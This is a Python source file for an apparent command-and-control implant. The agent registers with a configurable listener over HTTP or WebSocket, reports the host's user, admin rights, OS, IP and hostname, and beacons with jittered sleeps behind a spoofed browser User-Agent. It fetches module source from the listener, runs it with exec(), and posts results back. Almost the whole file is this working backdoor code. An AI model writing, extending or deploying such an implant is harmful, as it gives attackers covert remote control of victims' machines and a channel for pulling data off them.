import base64
import ctypes
import email
import getpass
import hashlib
import json
import locale
import logging  # DEBUG
import os
import platform
import random
import socket
import struct
import time
import urllib.error
import urllib.request
import uuid
from email import policy

TRANSPORT = "http"
REMOTE_HOST = "127.0.0.1"
REMOTE_PORT = 1337
SLEEP_TIME = 1.0
SLEEP_TIME_JITTER = 0.5
TASKS_URL_PATHS = ["/tasks"]
RESULTS_URL_PATHS = ["/results"]
REGISTRATION_URL_PATHS = ["/register"]
WS_URL_PATHS = ["/ws"]
EXTRA_HEADERS = {"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:146.0)"}
AGENT_TYPE = "eula_multi"


CAPABILITY_DISPATCH = {}


def sleep_random(sleep_time, sleep_time_jitter):
    jitter_range = sleep_time * sleep_time_jitter
    random_jitter = random.uniform(-jitter_range, jitter_range)
    time_to_sleep = sleep_time + random_jitter
    if time_to_sleep < 0:
        time_to_sleep = 0
    time.sleep(time_to_sleep)


class TaskLaunchMessage:
    def __init__(self, task_id, command, arguments, data, payload):
        self.task_id = task_id
        self.command = command
        self.arguments = arguments
        self.data = data
        self.payload = payload


class TaskInputMessage:
    def __init__(self, task_id, data, payload):
        self.task_id = task_id
        self.data = data
        self.payload = payload


class TaskPreemptedError(Exception):
    def __init__(self, task_launch_message):
        super().__init__(
            f"Task preempted by incoming launch message {task_launch_message.task_id}"
        )
        self.task_launch_message = task_launch_message


class CapabilityContext:
    def __init__(self, task_launch_message, connection):
        self.task_id = task_launch_message.task_id
        self.command = task_launch_message.command
        self.arguments = task_launch_message.arguments
        self.data = task_launch_message.data
        self.connection = connection


class ModuleLoader:
    def __init__(self):
        self._loaded_modules = {}

    def load_module(self, module_name, module_source_code):
        if module_name in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to load module. Module '{module_name}' is already loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to load module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to load module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Loaded module '{module_name}'.",
            "data": {},
        }

    def unload_module(self, module_name: str):
        if module_name in self._loaded_modules:
            del self._loaded_modules[module_name]
            return {
                "success": True,
                "message": f"Unloaded module '{module_name}'.",
                "data": {},
            }
        else:
            return {
                "success": False,
                "message": (
                    f"Failed to unload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

    def reload_module(self, module_name, module_source_code):
        if module_name not in self._loaded_modules:
            return {
                "success": False,
                "message": (
                    f"Failed to reload module. Module '{module_name}' is not currently "
                    "loaded."
                ),
                "data": {},
            }

        try:
            module_namespace = {}
            exec(module_source_code, module_namespace)
        except Exception as exc:
            return {
                "success": False,
                "message": f"Failed to reload module. {exc}",
                "data": {},
            }

        try:
            self._loaded_modules[module_name] = module_namespace["Module"]()
        except KeyError:
            return {
                "success": False,
                "message": "Failed to reload module. Module class not found in module",
                "data": {},
            }

        return {
            "success": True,
            "message": f"Reloaded module '{module_name}'.",
            "data": {},
        }

    def run_module(self, module_name, context):
        self._loaded_modules[module_name].run_module(context=context)

    def get_loaded_module_names(self):
        return list(self._loaded_modules.keys())


class Connection:
    def __init__(
        self,
        remote_host,
        remote_port,
        sleep_time,
        sleep_time_jitter,
        tasks_url_paths,
        results_url_paths,
        registration_url_paths,
    ):
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.sleep_time = sleep_time
        self.sleep_time_jitter = sleep_time_jitter
        self.tasks_url_paths = tasks_url_paths
        self.results_url_paths = results_url_paths
        self.registration_url_paths = registration_url_paths

        host = (
            f"[{self.remote_host}]"
            if ":" in self.remote_host and not self.remote_host.startswith("[")
            else self.remote_host
        )
        self._listener_base_url = f"http://{host}:{self.remote_port}"
        self._agent_id = None

    def register_with_listener(self, agent_data):
        register_request = urllib.request.Request(
            f"{self._listener_base_url}{random.choice(self.registration_url_paths)}",
            data=json.dumps(agent_data).encode(),
            method="POST",
            headers=EXTRA_HEADERS,
        )
        with urllib.request.urlopen(register_request, timeout=30) as agent_id_response:
            agent_id = json.loads(agent_id_response.read().decode())["agent_id"]
        self._agent_id = agent_id
        return agent_id

    def _get_task_message_from_listener(self):
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        while True:
            get_task_message_request = urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.tasks_url_paths)}",
                headers={**EXTRA_HEADERS, "Cookie": self._agent_id},
            )
            with urllib.request.urlopen(get_task_message_request, timeout=30) as resp:
                if resp.status != 200:
                    sleep_random(self.sleep_time, self.sleep_time_jitter)
                    continue

                body = resp.read()
                content_type = (
                    resp.headers.get_content_type()
                )  # 'application/json' or 'multipart/mixed'

                if content_type == "application/json":
                    task_message_json = json.loads(body)
                    payload = None
                elif content_type.startswith("multipart/"):
                    # body alone has no headers, so prepend the Content-Type line
                    # (with boundary) that the email parser needs to split parts
                    header = (
                        f"Content-Type: {resp.headers['Content-Type']}\r\n\r\n".encode(
                            "ascii"
                        )
                    )
                    msg = email.message_from_bytes(header + body, policy=policy.default)

                    task_message_json = None
                    payload = None
                    for part in msg.iter_parts():
                        name = part.get_param("name", header="Content-Disposition")
                        if name == "json":
                            task_message_json = json.loads(
                                part.get_payload(decode=True)
                            )
                        elif name == "payload":
                            payload = part.get_payload(decode=True)
                        else:
                            raise RuntimeError(f"Unexpected part name: {name}")
                    if task_message_json is None:
                        raise ValueError("Multipart response missing 'json' part")
                else:
                    raise ValueError(f"Unexpected content type: {content_type}")

            logging.debug("GET %s", task_message_json)  # DEBUG
            if "command" in task_message_json and "arguments" in task_message_json:
                return TaskLaunchMessage(
                    task_message_json["task_id"],
                    task_message_json["command"],
                    task_message_json["arguments"],
                    task_message_json["data"],
                    payload,
                )

            return TaskInputMessage(
                task_message_json["task_id"],
                task_message_json["data"],
                payload,
            )

    def get_task_message_from_listener(self):
        return self._get_task_message_from_listener()

    def get_task_launch_message_from_listener(self):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                return task_message
            logging.warning(  # DEBUG
                f"Ignoring stray {type(task_message).__name__} for task "  # DEBUG
                f"{task_message.task_id} while waiting for a launch message"  # DEBUG
            )  # DEBUG

    def get_task_input_message_from_listener(self, expected_task_id=None):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                raise TaskPreemptedError(task_launch_message=task_message)
            if (
                expected_task_id is not None
                and task_message.task_id != expected_task_id
            ):
                logging.warning(  # DEBUG
                    f"Ignoring stray TaskInputMessage for task {task_message.task_id} "  # DEBUG
                    f"while running {expected_task_id}"  # DEBUG
                )  # DEBUG
                continue
            return task_message

    def post_task_message_to_listener(
        self, task_id, success, message="", data=None, payload=None
    ):
        if data is None:
            data = {}
        if self._agent_id is None:
            raise RuntimeError("Agent not registered with listener")

        task_output_message_json = {
            "task_id": task_id,
            "success": success,
            "message": message,
            "data": data,
        }

        if payload is not None:
            # Generate a unique boundary
            boundary = str(uuid.uuid4())

            # Define the Content-Type header
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": f"multipart/form-data; boundary={boundary}",
            }

            # Construct the body as bytes
            body = []

            # JSON Metadata
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="json"')
            body.append(b"Content-Type: application/json")
            body.append(b"")  # Blank line before data
            body.append(json.dumps(task_output_message_json).encode("utf-8"))

            # Binary Data
            body.append(f"--{boundary}".encode())
            body.append(b'Content-Disposition: form-data; name="payload"')
            body.append(b"Content-Type: application/octet-stream")
            body.append(b"")  # Blank line before data
            body.append(payload)

            # Close the request
            body.append(f"--{boundary}--".encode())
            body.append(b"")

            # Join all parts with CRLF
            data = b"\r\n".join(body)
        else:
            data = json.dumps(task_output_message_json).encode()
            headers = {
                **EXTRA_HEADERS,
                "Cookie": self._agent_id,
                "Content-Type": "application/json",
            }

        with urllib.request.urlopen(
            urllib.request.Request(
                f"{self._listener_base_url}{random.choice(self.results_url_paths)}",
                data=data,
                headers=headers,
                method="POST",
            ),
            timeout=30,
        ):
            pass
        logging.debug(  # DEBUG
            f"POST {task_output_message_json} {len(payload) if payload else 0} "  # DEBUG
            "payload byte(s)"  # DEBUG
        )  # DEBUG

    def close(self):
        self._agent_id = None


class WSConnection:
    """Minimal stdlib RFC 6455 WebSocket client matching Connection's interface."""

    is_push = True
    _WS_GUID = "258EAFA5-E914-47DA-95CA-C5AB0DC85B11"

    def __init__(
        self,
        remote_host,
        remote_port,
        sleep_time,
        sleep_time_jitter,
        ws_url_paths,
        extra_headers=None,
    ):
        self.remote_host = remote_host
        self.remote_port = remote_port
        self.sleep_time = sleep_time
        self.sleep_time_jitter = sleep_time_jitter
        self.ws_url_paths = ws_url_paths
        self.extra_headers = (
            dict(EXTRA_HEADERS) if extra_headers is None else dict(extra_headers)
        )
        self._sock = None
        self._buf = bytearray()
        self._agent_id = None

    def close(self):
        self._agent_id = None
        self._buf = bytearray()
        if self._sock is not None:
            try:
                self._send_frame(0x8, b"")
            except OSError:
                pass
            try:
                self._sock.close()
            except OSError:
                pass
            self._sock = None

    def _recv_exact(self, n):
        while len(self._buf) < n:
            chunk = self._sock.recv(max(4096, n - len(self._buf)))
            if not chunk:
                raise ConnectionResetError("WebSocket connection closed by listener")
            self._buf.extend(chunk)
        out = bytes(self._buf[:n])
        del self._buf[:n]
        return out

    def _connect(self):
        self.close()
        host = self.remote_host.strip("[]")
        sock = socket.create_connection((host, self.remote_port), timeout=30)
        sock.settimeout(None)
        self._sock = sock
        self._buf = bytearray()

        ws_path = random.choice(self.ws_url_paths)
        ws_key = base64.b64encode(os.urandom(16)).decode("ascii")
        host_header = (
            f"[{host}]:{self.remote_port}"
            if ":" in host
            else f"{host}:{self.remote_port}"
        )
        reserved = {
            "host",
            "upgrade",
            "connection",
            "sec-websocket-key",
            "sec-websocket-version",
        }
        headers = [
            f"GET {ws_path} HTTP/1.1",
            f"Host: {host_header}",
            "Upgrade: websocket",
            "Connection: Upgrade",
            f"Sec-WebSocket-Key: {ws_key}",
            "Sec-WebSocket-Version: 13",
        ]
        for k, v in self.extra_headers.items():
            if k.lower() not in reserved:
                headers.append(f"{k}: {v}")
        request_bytes = ("\r\n".join(headers) + "\r\n\r\n").encode("utf-8")
        sock.sendall(request_bytes)

        # Read HTTP upgrade response headers.
        sock.settimeout(30)
        while b"\r\n\r\n" not in self._buf:
            chunk = sock.recv(4096)
            if not chunk:
                self.close()
                raise ConnectionResetError("WebSocket handshake closed before headers")
            self._buf.extend(chunk)
        sock.settimeout(None)

        header_end = self._buf.index(b"\r\n\r\n")
        raw_headers = bytes(self._buf[:header_end]).decode("latin-1")
        del self._buf[: header_end + 4]

        header_lines = raw_headers.split("\r\n")
        status_parts = header_lines[0].split(" ", 2)
        if len(status_parts) < 2 or status_parts[1] != "101":
            self.close()
            raise ConnectionError(f"WebSocket handshake failed: {header_lines[0]}")

        resp_headers = {}
        for line in header_lines[1:]:
            if ":" in line:
                k, v = line.split(":", 1)
                resp_headers[k.strip().lower()] = v.strip()

        expected_accept = base64.b64encode(
            hashlib.sha1((ws_key + self._WS_GUID).encode("ascii")).digest()
        ).decode("ascii")
        if resp_headers.get("sec-websocket-accept") != expected_accept:
            self.close()
            raise ConnectionError("Invalid Sec-WebSocket-Accept from listener")

    def _send_frame(self, opcode, payload):
        if self._sock is None:
            raise ConnectionResetError("WebSocket is not connected")
        length = len(payload)
        header = bytearray([0x80 | (opcode & 0x0F)])
        if length < 126:
            header.append(0x80 | length)
        elif length < 65536:
            header.append(0x80 | 126)
            header.extend(struct.pack(">H", length))
        else:
            header.append(0x80 | 127)
            header.extend(struct.pack(">Q", length))

        mask = os.urandom(4)
        header.extend(mask)
        masked = bytes(b ^ mask[i & 3] for i, b in enumerate(payload))
        self._sock.sendall(bytes(header) + masked)

    def _recv_message(self):
        if self._sock is None:
            raise ConnectionResetError("WebSocket is not connected")
        msg_opcode = None
        fragments = bytearray()
        while True:
            b0, b1 = self._recv_exact(2)
            fin = bool(b0 & 0x80)
            opcode = b0 & 0x0F
            masked = bool(b1 & 0x80)
            length = b1 & 0x7F
            if length == 126:
                length = struct.unpack(">H", self._recv_exact(2))[0]
            elif length == 127:
                length = struct.unpack(">Q", self._recv_exact(8))[0]

            mask_key = self._recv_exact(4) if masked else None
            payload = self._recv_exact(length) if length else b""
            if mask_key is not None:
                payload = bytes(b ^ mask_key[i & 3] for i, b in enumerate(payload))

            if opcode == 0x9:  # Ping
                self._send_frame(0xA, payload)
                continue
            if opcode == 0xA:  # Pong
                continue
            if opcode == 0x8:  # Close
                self.close()
                raise ConnectionResetError("WebSocket closed by listener")

            if opcode != 0x0:
                msg_opcode = opcode
                fragments = bytearray(payload)
            else:
                fragments.extend(payload)

            if fin:
                return msg_opcode, bytes(fragments)

    def register_with_listener(self, agent_data):
        self._connect()
        self._send_frame(0x1, json.dumps(agent_data).encode("utf-8"))
        opcode, data = self._recv_message()
        if opcode != 0x1:
            self.close()
            raise ConnectionError("Unexpected non-text registration response")
        agent_id = json.loads(data.decode("utf-8"))["agent_id"]
        self._agent_id = agent_id
        return agent_id

    def _get_task_message_from_listener(self):
        if self._agent_id is None or self._sock is None:
            raise ConnectionResetError("Agent not registered with listener")
        opcode, data = self._recv_message()
        if opcode == 0x1:
            task_message_json = json.loads(data.decode("utf-8"))
            payload = None
        elif opcode == 0x2:
            if len(data) < 4:
                raise ValueError("Binary WebSocket message missing JSON length prefix")
            json_len = struct.unpack(">I", data[:4])[0]
            task_message_json = json.loads(data[4 : 4 + json_len].decode("utf-8"))
            payload = data[4 + json_len :]
        else:
            raise ValueError(f"Unexpected WebSocket opcode: {opcode}")

        logging.debug("WS RECV %s", task_message_json)  # DEBUG
        if "command" in task_message_json and "arguments" in task_message_json:
            return TaskLaunchMessage(
                task_message_json["task_id"],
                task_message_json["command"],
                task_message_json["arguments"],
                task_message_json["data"],
                payload,
            )
        return TaskInputMessage(
            task_message_json["task_id"],
            task_message_json["data"],
            payload,
        )

    def get_task_message_from_listener(self):
        return self._get_task_message_from_listener()

    def get_task_launch_message_from_listener(self):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                return task_message
            logging.warning(  # DEBUG
                f"Ignoring stray {type(task_message).__name__} for task "  # DEBUG
                f"{task_message.task_id} while waiting for a launch message"  # DEBUG
            )  # DEBUG

    def get_task_input_message_from_listener(self, expected_task_id=None):
        while True:
            task_message = self._get_task_message_from_listener()
            if isinstance(task_message, TaskLaunchMessage):
                raise TaskPreemptedError(task_launch_message=task_message)
            if (
                expected_task_id is not None
                and task_message.task_id != expected_task_id
            ):
                logging.warning(  # DEBUG
                    f"Ignoring stray TaskInputMessage for task {task_message.task_id} "  # DEBUG
                    f"while running {expected_task_id}"  # DEBUG
                )  # DEBUG
                continue
            return task_message

    def post_task_message_to_listener(
        self, task_id, success, message="", data=None, payload=None
    ):
        if data is None:
            data = {}
        if self._agent_id is None or self._sock is None:
            raise ConnectionResetError("Agent not registered with listener")

        task_output_message_json = {
            "task_id": task_id,
            "success": success,
            "message": message,
            "data": data,
        }
        json_bytes = json.dumps(task_output_message_json).encode("utf-8")
        if payload is None:
            self._send_frame(0x1, json_bytes)
        else:
            frame = struct.pack(">I", len(json_bytes)) + json_bytes + payload
            self._send_frame(0x2, frame)
        logging.debug(  # DEBUG
            f"WS SEND {task_output_message_json} {len(payload) if payload else 0} "  # DEBUG
            "payload byte(s)"  # DEBUG
        )  # DEBUG


class Agent:
    def __init__(
        self,
        connection,
        module_loader,
    ):
        self.connection = connection
        self.module_loader = module_loader
        self.capability_dispatch = dict(CAPABILITY_DISPATCH)

    def _sleep(self):
        sleep_random(self.connection.sleep_time, self.connection.sleep_time_jitter)

    def run_agent(self):
        def get_is_admin():
            try:
                return os.getuid() == 0
            except AttributeError:
                try:
                    return ctypes.windll.shell32.IsUserAnAdmin() != 0
                except Exception:
                    return False

        def get_local_ip():
            test_socket = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            test_socket.settimeout(0)
            try:
                test_socket.connect(("10.254.254.254", 1))
                local_ip = test_socket.getsockname()[0]
            except Exception:
                local_ip = "127.0.0.1"
            finally:
                test_socket.close()
            return local_ip

        def get_user():
            try:
                return getpass.getuser()
            except Exception:
                return None

        agent_data_querying_functions = {
            "agent_type": lambda: AGENT_TYPE,
            "supported_capabilities": lambda: sorted(self.capability_dispatch.keys()),
            "user": get_user,
            "is_admin": get_is_admin,
            "os": lambda: platform.system() + " " + platform.release(),
            "version": platform.version,
            "arch": platform.machine,
            "pid": os.getpid,
            "locale": lambda: " ".join(str(x) for x in locale.getlocale()),
            "local_ip": get_local_ip,
            "hostname": platform.node,
        }
        agent_data = {}
        for data_name, data_function in agent_data_querying_functions.items():
            try:
                agent_data[data_name] = data_function()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                pass

        while True:
            try:
                while True:
                    try:
                        self.connection.register_with_listener(agent_data=agent_data)
                        break
                    except urllib.error.URLError, OSError:
                        self._sleep()

                pending_launch = None
                while True:
                    try:
                        if pending_launch is not None:
                            task_launch_message = pending_launch
                            pending_launch = None
                        else:
                            task_launch_message = (
                                self.connection.get_task_launch_message_from_listener()
                            )
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        continue
                    except OSError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        self._sleep()
                        break

                    disconnect = False
                    command = task_launch_message.command
                    capability_context = CapabilityContext(
                        task_launch_message=task_launch_message,
                        connection=self.connection,
                    )

                    try:
                        if command in self.capability_dispatch:
                            if command == "disconnect":
                                disconnect = self.capability_dispatch[command](
                                    capability_context
                                )
                            else:
                                self.capability_dispatch[command](capability_context)
                        else:
                            self.module_loader.run_module(
                                module_name=command,
                                context=capability_context,
                            )
                    except TaskPreemptedError as exc:
                        logging.info(  # DEBUG
                            f"Task {capability_context.task_id} preempted by "  # DEBUG
                            f"incoming launch {exc.task_launch_message.task_id}"  # DEBUG
                        )  # DEBUG
                        pending_launch = exc.task_launch_message
                        continue
                    except urllib.error.HTTPError as exc:
                        if exc.code == 401:
                            break
                        logging.error(exc, exc_info=exc)  # DEBUG
                    except urllib.error.URLError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        pass
                    except OSError as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        break
                    except Exception as exc:
                        logging.error(exc, exc_info=exc)  # DEBUG
                        try:
                            self.connection.post_task_message_to_listener(
                                task_id=capability_context.task_id,
                                success=False,
                                message=(
                                    f"Failed to run command '{command}'. "
                                    f"{exc.__class__.__name__}: {exc}"
                                ),
                                data={
                                    "type": exc.__class__.__name__,
                                    "message": str(exc),
                                },
                            )
                        except urllib.error.HTTPError as post_exc:
                            if post_exc.code == 401:
                                break
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                        except urllib.error.URLError as post_exc:
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                            pass
                        except OSError as post_exc:
                            logging.error(post_exc, exc_info=post_exc)  # DEBUG
                            break
                    if disconnect:
                        close_fn = getattr(self.connection, "close", None)
                        if close_fn is not None:
                            close_fn()
                        break
                    if not getattr(self.connection, "is_push", False):
                        self._sleep()
            except Exception as exc:
                logging.error(exc, exc_info=exc)  # DEBUG
                self._sleep()


def main():
    logging.basicConfig(level=logging.DEBUG)  # DEBUG
    if TRANSPORT == "ws":
        connection = WSConnection(
            remote_host=REMOTE_HOST,
            remote_port=REMOTE_PORT,
            sleep_time=SLEEP_TIME,
            sleep_time_jitter=SLEEP_TIME_JITTER,
            ws_url_paths=WS_URL_PATHS,
            extra_headers=EXTRA_HEADERS,
        )
    else:
        connection = Connection(
            remote_host=REMOTE_HOST,
            remote_port=REMOTE_PORT,
            sleep_time=SLEEP_TIME,
            sleep_time_jitter=SLEEP_TIME_JITTER,
            tasks_url_paths=TASKS_URL_PATHS,
            results_url_paths=RESULTS_URL_PATHS,
            registration_url_paths=REGISTRATION_URL_PATHS,
        )
    module_loader = ModuleLoader()
    agent = Agent(connection=connection, module_loader=module_loader)
    agent.run_agent()


if __name__ == "__main__":
    main()
